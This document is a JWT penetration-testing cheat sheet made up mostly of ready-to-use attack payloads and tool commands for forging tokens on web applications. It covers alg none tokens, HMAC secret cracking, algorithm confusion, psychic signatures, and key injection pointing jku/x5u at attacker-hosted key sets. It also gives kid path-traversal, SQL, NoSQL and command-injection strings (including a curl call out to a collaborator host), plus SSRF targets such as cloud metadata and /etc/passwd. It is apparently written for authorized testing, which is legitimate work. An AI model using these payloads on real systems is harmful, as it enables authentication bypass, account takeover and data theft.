# JWT pentest payloads

Notation: `H` = original header segment, `P` = original payload segment, `S` = original signature,
`P'` = tampered payload (e.g. `sub=admin`, `role=admin`, `exp=+10y`), `b64u()` = base64url without padding.

Generator: `python jwt_payloads.py <JWT> [options]` builds every payload below from one captured token
and writes `payloads.txt` (Intruder list) + `payloads.json` (id → test). See section 13.

---

## 0. Recon (do first)

**Where the token travels:** `Authorization: Bearer`, cookies (`token`, `jwt`, `access_token`, `id_token`, `session`),
query params (`?token=`, `?access_token=`, `?jwt=`), POST bodies, WebSocket handshake, `X-Auth-Token`, mobile app storage.

**Read the header:** `alg`, `typ`, `kid`, `jku`, `jwk`, `x5u`, `x5c`, `cty`, `crit`, `b64`, `zip`. Each optional field is an attack surface.

**Read the payload:** `exp`/`iat` lifetime, `aud`, `iss`, `jti`, role/scope/tenant claims, PII or secrets in cleartext.

**Public key locations** (needed for alg confusion):
```
/.well-known/jwks.json            /.well-known/openid-configuration   (-> jwks_uri)
/.well-known/oauth-authorization-server
/jwks.json  /jwks  /keys  /certs  /api/keys  /oauth/jwks  /oauth2/jwks  /api/auth/jwks
/oauth2/v1/keys  /oauth2/default/v1/keys                          (Okta)
/realms/<realm>/protocol/openid-connect/certs  (/auth/realms/... on old Keycloak)
https://login.microsoftonline.com/<tenant>/discovery/v2.0/keys     (Entra ID)
https://<tenant>.auth0.com/.well-known/jwks.json                   (Auth0)
https://cognito-idp.<region>.amazonaws.com/<pool>/.well-known/jwks.json
/oauth/discovery/keys                                             (GitLab)
```
Also: JS bundles and source maps, mobile app resources, the server TLS cert (key reuse):
`openssl s_client -connect host:443 </dev/null | openssl x509 -pubkey -noout > tls_pub.pem`
No exposed key → derive it from two tokens signed by the same key: `docker run --rm -it portswigger/sig2n <JWT1> <JWT2>`

**Pick an oracle endpoint** that returns user-specific data (`/api/me`, `/profile`). Record status + length for:

| Control | Expected |
|---|---|
| original token | accepted |
| original token, one signature char changed | rejected (if accepted: no verification at all) |
| token after `exp` | rejected |
| no token | rejected |

---

## 1. Signature not verified

| Payload | Tests |
|---|---|
| `H.P'.S` | `decode()` used instead of `verify()` |
| `H.P.` | signature stripped |
| `H.P` | signature segment missing |
| `H.P'.` | empty signature accepted (CVE-2020-28042 ServiceStack) |
| `H.P'.AAAA` / `H.P'.!!!` | garbage / non-base64 signature, error handling |
| `H.P'.<sig from another user's token>` | signature not bound to payload |

---

## 2. `alg: none`

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.<P'>.      {"alg":"none","typ":"JWT"}
eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.<P'>.      {"alg":"None","typ":"JWT"}
eyJhbGciOiJOT05FIiwidHlwIjoiSldUIn0.<P'>.      {"alg":"NONE","typ":"JWT"}
eyJhbGciOiJuT25FIiwidHlwIjoiSldUIn0.<P'>.      {"alg":"nOnE","typ":"JWT"}
```
All 16 case permutations, plus:
- `alg:none` with the original signature kept: `b64u({"alg":"none"}).P'.S`
- no trailing dot: `b64u({"alg":"none"}).P'`
- `alg` removed / `null` / `""` / `"none "` / `["none"]` / `false` / `0`
- duplicate key: `{"alg":"HS256","alg":"none"}` and `{"alg":"none","alg":"HS256"}` (parser differential)
- CVE-2018-1000531 (prime-jwt), CVE-2022-23540 (jsonwebtoken: no `algorithms` + falsy key → none)

---

## 3. Weak HMAC secret (HS256/384/512)

Offline, no requests to the target:
```
hashcat -a 0 -m 16500 jwt.txt jwt.secrets.list            # wallarm/jwt-secrets wordlist
hashcat -a 0 -m 16500 jwt.txt rockyou.txt -r rules/best64.rule
hashcat -a 3 -m 16500 jwt.txt ?a?a?a?a?a?a -i
python3 jwt_tool.py <JWT> -C -d jwt.secrets.list
```
Secrets that show up in real apps: `secret`, `your-256-bit-secret` (old jwt.io default),
`a-string-secret-at-least-256-bits-long` (current jwt.io default), `shhhhh`, `shhhhhared-secret` (README samples),
`keyboard cat`, `changeme`, `jwt_secret`, `undefined` / `null` / `None` (missing env var stringified),
`09d25e094faa6ca2556c818166b7a9563b93f7099f6f0f4caa6cf63b88e8d3e7` (FastAPI tutorial key), empty string
(CVE-2019-20933 InfluxDB).

Online spray (the verifying service can have a different/missing secret than the issuer): sign `P'` with each default above.

Cracked → re-sign anything. The finding is the weak secret itself, plus every privilege you reach with it.

---

## 4. Algorithm confusion (RS*/PS*/ES* → HS*)

The server verifies with `verify(token, publicKey)` and lets the token pick `alg`. Switch `alg` to `HS256`
and HMAC-sign `P'` using the **public key bytes as the secret**. The exact byte form matters, so try them all:

| HMAC key = | Notes |
|---|---|
| PEM `-----BEGIN PUBLIC KEY-----` with trailing `\n` | most common |
| same, no trailing `\n` / CRLF line endings | |
| PEM `-----BEGIN RSA PUBLIC KEY-----` (PKCS#1) | CVE-2017-11424 PyJWT, CVE-2023-48223 fast-jwt |
| PEM body only (no BEGIN/END, no newlines) | |
| DER (SPKI and PKCS#1) | |
| OpenSSH `ssh-rsa AAAA...` / `ecdsa-sha2-nistp256 ...` | CVE-2022-29217 PyJWT |
| JWK JSON string, x5c certificate PEM | |

Keep the original `kid` so the server picks the same key. Also try `HS384`/`HS512` matching the original hash size.
CVEs: CVE-2015-9235 (jsonwebtoken), CVE-2016-10555 (jwt-simple), CVE-2016-5431 (PHP JOSE), CVE-2022-23541 (jsonwebtoken).
```
python3 jwt_tool.py <JWT> -X k -pk public.pem
python jwt_payloads.py <JWT> --pubkey jwks.json        # all formats above
```

---

## 5. Psychic signatures, CVE-2022-21449 (Java 15–18 ECDSA)

`alg: ES256` + signature `r = s = 0`:
```
<b64u({"alg":"ES256",...})>.<P'>.AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
<b64u({"alg":"ES256",...})>.<P'>.MAYCAQACAQA        (DER form)
```
ES384 = 128 `A`, ES512 = 176 `A`. Try even when the original alg is RS256 (verifier may follow the token's alg).
`jwt_tool -X p`.

---

## 6. Key injection headers: `jwk`, `jku`, `x5u`, `x5c`

### 6.1 Embedded `jwk` (CVE-2018-0114 node-jose)
Sign with your own private key and ship the matching public key inside the header:
```json
{"alg":"RS256","typ":"JWT","kid":"jwt-pt-attacker",
 "jwk":{"kty":"RSA","e":"AQAB","n":"<your n>","kid":"jwt-pt-attacker"}}
```
Variants: original `kid` + your `jwk`; `jwk` with no `kid`; EC key with ES256; symmetric
`"jwk":{"kty":"oct","k":"cHduZWQ"}` + HS256 signed with `pwned`. Burp JWT Editor → Attack → Embedded JWK. `jwt_tool -X i`.

### 6.2 `jku` (JWK Set URL)
Host your JWKS (`attacker/jwks.json` from the script) and point `jku` at it, `kid` = a kid in your set:
```json
{"alg":"RS256","typ":"JWT","kid":"jwt-pt-attacker","jku":"https://ATTACKER/jwks.json"}
```
Allow-list bypasses (`T` = trusted host, `A` = attacker host):
```
https://T@A/jwks.json                  https://T:443@A/jwks.json
https://T\@A/jwks.json                 https://A\@T/jwks.json          (WHATWG vs RFC 3986 parsers)
https://A/jwks.json#@T                 https://A/jwks.json?@T
https://A/jwks.json#T                  https://A/T/jwks.json
https://T%40A/jwks.json                https://A%23.T/jwks.json
https://T.A/jwks.json                  (wildcard DNS on your domain)
https://evilT/jwks.json                (endsWith check without the dot: register it)
https://T/<open-redirect>?url=https://A/jwks.json
https://T/<upload-path>/jwks.json      (file upload on the trusted host)
https://T/.well-known/../uploads/jwks.json
http://A/jwks.json   //A/jwks.json
```
SSRF/LFI through the key fetch (blind → Collaborator; also watch errors and timing):
```
http://<collab>/jku   http://127.0.0.1:<port>/   http://169.254.169.254/latest/meta-data/   file:///etc/passwd
```
`jwt_tool -X s -ju https://ATTACKER/jwks.json`

### 6.3 `x5u`
Same as `jku`, URL to a PEM certificate chain (`attacker/cert.pem`). Some libraries expect a JWKS at `x5u`: try both.

### 6.4 `x5c`
Self-signed certificate embedded in the header; vulnerable libraries trust the chain without anchoring to a CA:
```json
{"alg":"RS256","kid":"jwt-pt-attacker","x5c":["<base64 DER of your self-signed cert>"],"x5t#S256":"<thumbprint>"}
```

---

## 7. `kid` injection

`kid` usually feeds a file read, DB lookup, cache key or URL fetch **before** signature verification.
Sign with `HS256` (or the HS size of the original alg) using the key the injection makes the server load.

### 7.1 Path traversal to a file with known content
| `kid` | HMAC key |
|---|---|
| `../../../../../../../../../dev/null` | `""` |
| `/dev/null` | `""` |
| `....//....//....//....//....//....//....//....//dev/null` | `""` (non-recursive `../` strip) |
| `..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fdev%2fnull` (and `%252f`) | `""` |
| `../../../../../../../../../dev/null\u0000` | `""` (cut an appended `.pem`/`.key`) |
| `../../../../../../../../../proc/sys/kernel/randomize_va_space` | `"2\n"` or `"2"` |
| `../../../../../../../../../proc/sys/kernel/ostype` | `"Linux\n"` or `"Linux"` |
| `../../../../../../../../../sys/class/net/lo/address` | `"00:00:00:00:00:00\n"` |
| `NUL`, `..\..\..\..\..\..\NUL` (Windows) | `""` |
| a public static file (`../../public/robots.txt`, `../../static/js/app.js`) | its exact bytes |

HMAC pads short keys with zeros, so key `""` and key `"\x00"` give the same signature. That is why Burp JWT Editor
labs use `k = "AA=="`: it is the empty key in a form the tool accepts.

### 7.2 SQL injection
Key the query returns = `pwned` → sign with `pwned`:
```
x' UNION SELECT 'pwned'-- -
x' UNION SELECT 'pwned'#
x" UNION SELECT "pwned"-- -
x') UNION SELECT 'pwned'-- -
0 UNION SELECT 'pwned'
x' UNION SELECT 'pwned' FROM dual-- -              (Oracle)
x' UNION ALL SELECT 'pwned','pwned'-- -            (column count)
x' UNION SELECT 'cHduZWQ='-- -                     (key stored base64)
```
Detection: `'`, `"`, `x' OR '1'='1`, `x' AND SLEEP(5)-- -`, `x' AND 1=(SELECT 1 FROM PG_SLEEP(5))-- -`,
`x'; WAITFOR DELAY '0:0:5'-- -`, `x' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -`. Then sqlmap with `*` in the kid
(the signature does not need to be valid for the lookup to run).

### 7.3 NoSQL / type confusion
`"kid":{"$ne":null}`, `"kid":{"$gt":""}`, `"kid":["a","b"]`, `"kid":1`, `"kid":true`

### 7.4 Command injection (Ruby `open("|...")`, shell-outs)
```
|sleep 10        x;sleep 10;      x|sleep 10       x$(sleep 10)     x`sleep 10`     x||sleep 10||
x&ping -n 11 127.0.0.1&
|nslookup <collab>   x;nslookup <collab>;   x$(nslookup <collab>)   x;curl http://<collab>/kid;
```

### 7.5 kid as URL / cache key
`http://<collab>/kid` (SSRF), `../../../../etc/passwd` (look for error text / latency), the `kid` of another tenant's key.

---

## 8. Claim tampering

Only after you can produce an accepted signature (sections 1–7), or when the server issues tokens with
claims you control (registration with `username=admin`, profile fields reflected into the token).

| Claim | Payloads |
|---|---|
| identity (`sub`, `user_id`, `email`, `username`, `upn`, `oid`) | other user's id, `admin`, `0`, `1`, `-1`, `"1"` vs `1`, `1.0`, `[1]`, `""`, `null`, `ADMIN`, `admin ` (trailing space), `admin\u0000x`, `../admin`, `1 OR 1=1`, `admin' -- -` |
| role/scope (`role`, `roles`, `groups`, `scope`, `scp`, `permissions`) | `admin`, `Admin`, `ADMIN`, `administrator`, `superadmin`, `root`, `*`, `["admin"]`, `["admin","user"]`, `"<orig> admin"`, `admin:*` |
| flags (`admin`, `isAdmin`, `is_staff`, `superuser`) | `true`, `"true"`, `1`, `"1"`, `"yes"` |
| add missing | `"role":"admin","admin":true,"isAdmin":true,"groups":["admin"],"scope":"admin"` |
| `exp` | +10y, removed, `0`, `null`, `"9999999999"` (string), float, `99999999999999999999` (overflow), `-1`, past value (must be rejected) |
| `nbf` / `iat` | future (must be rejected), removed |
| `aud` | removed, `[]` and `[""]` (CVE-2020-26160 jwt-go), `[orig,"other"]`, another service's audience |
| `iss` | removed, foreign, trailing `/`, case change |
| `jti` | removed, replay same `jti` |
| tenant (`tid`, `org_id`, `tenant`) | another tenant's id |
| `typ` / `token_use` / `token_type` | `access` ↔ `id` ↔ `refresh`, `at+jwt` |

Second-order: claims are often trusted after verification and land in SQL, templates, logs, file paths.
Put SQLi / SSTI (`{{7*7}}`, `${7*7}`) / XSS / path traversal in `username`, `email`, `name`, `tenant`.

---

## 9. Parser and serialization tricks

- **Duplicate claims:** `{"role":"user",...,"role":"admin"}` and `{"role":"admin",...,"role":"user"}`. The verifier and the consumer may pick different values.
- **Unicode escapes:** `"role":"admin"`; escaped key name `"role":"admin"` next to the real `role` (escape-unaware dedup/WAF).
- **JWS JSON serialization** (server accepts JSON form?): `{"protected":"H","payload":"P","signature":"S"}`; then `{"protected":"<none hdr>","payload":"P'","signature":""}`.
- **CVE-2022-39227 python-jwt polyglot:** `{"  H.P'.":"","protected":"H", "payload":"P","signature":"S"}`.
- **Nested JWT:** outer `{"alg":"none","cty":"JWT"}` wrapping an inner token (unsigned tampered, or the original).
- **`b64:false` + `crit:["b64"]`** (RFC 7797): unencoded payload; checks whether `crit` is enforced.
- **Encoding:** `=` padding on segments, standard base64 `+/` in the signature, an extra 4th segment, whitespace/newline inside the token.

---

## 10. Lifecycle and logic (no forging needed)

- Token still valid after: logout, password change, MFA reset, role downgrade, account disable/delete.
- Refresh token used as access token; `id_token` used as access token (`Authorization: Bearer <id_token>`).
- Refresh token reuse after rotation (old refresh token still works; no reuse detection).
- Token for service A replayed on service B (no/loose `aud`); staging/dev token replayed on prod (shared key).
- Token from another tenant/org accepted (no `tid`/`iss` check).
- JWTs from password-reset, email-verify, invite, or "magic link" flows accepted as session tokens (same key, no `typ` check).
- No `exp`, or a long lifetime with no revocation (`jti` deny-list missing).
- Header handling: send the token both in the cookie and the header with different users (which wins?);
  `Authorization: bearer` / `JWT` / no scheme; two `Authorization` headers.
- Transport: token in URL (logs, `Referer`, history), `localStorage` + any XSS = theft, cookie without
  `HttpOnly`/`Secure`/`SameSite`, accepted over plain HTTP.
- Disclosure: PII or secrets in the payload (it is only base64), verbose verification errors exposing library and version.

---

## 11. JWE (5 segments: `header.encrypted_key.iv.ciphertext.tag`)

- Decrypted inner JWT trusted without signature check: encrypt an inner `alg:none` token to the server's public encryption key (often in the same JWKS, `use:"enc"`).
- `alg: RSA1_5` → Bleichenbacher padding oracle if errors/timing differ.
- `ECDH-ES` invalid-curve attack (point not on curve) against unpatched libraries.
- `alg:"dir"` / key confusion between encryption and signing keys.
- DoS class, **only with written client approval**: `PBES2-*` with huge `p2c`, `zip:"DEF"` decompression bomb.

---

## 12. Tools

```
# jwt_tool (ticarpi/jwt_tool)
python3 jwt_tool.py <JWT>                                              # decode
python3 jwt_tool.py -t https://T/api/me -rh "Authorization: Bearer <JWT>" -M at -cv "<text only in a 200>"
python3 jwt_tool.py <JWT> -X a          # alg none
python3 jwt_tool.py <JWT> -X n          # null signature
python3 jwt_tool.py <JWT> -X b          # blank password
python3 jwt_tool.py <JWT> -X k -pk public.pem          # key confusion
python3 jwt_tool.py <JWT> -X i          # inline jwk
python3 jwt_tool.py <JWT> -X s -ju https://A/jwks.json # spoofed jku
python3 jwt_tool.py <JWT> -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""
python3 jwt_tool.py <JWT> -I -pc role -pv admin -S hs256 -p "<cracked secret>"
python3 jwt_tool.py <JWT> -C -d jwt.secrets.list

# Burp: JWT Editor (Attack menu: none, HMAC key confusion, embedded JWK), JSON Web Tokens (JWT4B)
# hashcat -m 16500     portswigger/sig2n (public key from 2 tokens)     wallarm/jwt-secrets wordlist
```

---

## 13. Generator (`jwt_payloads.py`)

```
# pass 1: every attack, tampered claims = your choice
python jwt_payloads.py "<JWT>" --impersonate admin --claim role=admin \
    --pubkey jwks.json \
    --attacker-url https://YOURHOST/jwks.json \
    --collab abc123.oastify.com \
    --open-redirect "https://T/logout?next={url}" \
    --wordlist jwt.secrets.list

# host jwt_out/attacker/jwks.json and cert.pem at --attacker-url (same folder)
# Burp Intruder: payload position = the whole token, payload list = jwt_out/payloads.txt
#   -> look up accepted request numbers in jwt_out/payloads.json

# pass 2: once a method works, get every claim variant (section 8/9) signed that way
python jwt_payloads.py "<JWT>" --forge none --none-alg NoNe --claim role=admin
python jwt_payloads.py "<JWT>" --forge secret --secret "secret1"
python jwt_payloads.py "<JWT>" --forge secret --secret-file public.pem          # alg confusion
python jwt_payloads.py "<JWT>" --forge secret --secret "" --header "kid=../../../../../../dev/null"
python jwt_payloads.py "<JWT>" --forge jwk
python jwt_payloads.py "<JWT>" --forge jku --attacker-url https://YOURHOST/jwks.json
```
`--only alg-none,kid` limits the output to some categories. Categories: baseline, signature, alg-none,
weak-secret, known-secret, alg-confusion, psychic-sig, jwk-embed, jku, x5u, x5c, kid-traversal, kid-sqli,
kid-nosqli, kid-cmdi, kid-ssrf, claims, format.

---

## 14. CVE map

| CVE | Library / product | Test |
|---|---|---|
| CVE-2015-9235 | jsonwebtoken (Node) | RS→HS confusion |
| CVE-2016-5431 | PHP JOSE | RS→HS confusion |
| CVE-2016-10555 | jwt-simple (Node) | RS→HS confusion |
| CVE-2017-11424 | PyJWT | confusion with PKCS#1 PEM key |
| CVE-2018-0114 | node-jose | embedded `jwk` |
| CVE-2018-1000531 | inversoft prime-jwt | `alg:none` |
| CVE-2019-20933 | InfluxDB | empty shared secret |
| CVE-2020-26160 | dgrijalva/jwt-go | `aud` as array bypass |
| CVE-2020-28042 | ServiceStack | empty signature |
| CVE-2022-21449 | Java 15–18 ECDSA | psychic signature |
| CVE-2022-23540 | jsonwebtoken | `none` when no `algorithms` and falsy key |
| CVE-2022-23541 | jsonwebtoken | key confusion via key callback |
| CVE-2022-29217 | PyJWT | confusion with OpenSSH-format key |
| CVE-2022-39227 | python-jwt | JSON/compact polyglot |
| CVE-2023-48223 | fast-jwt | confusion with `BEGIN RSA PUBLIC KEY` |
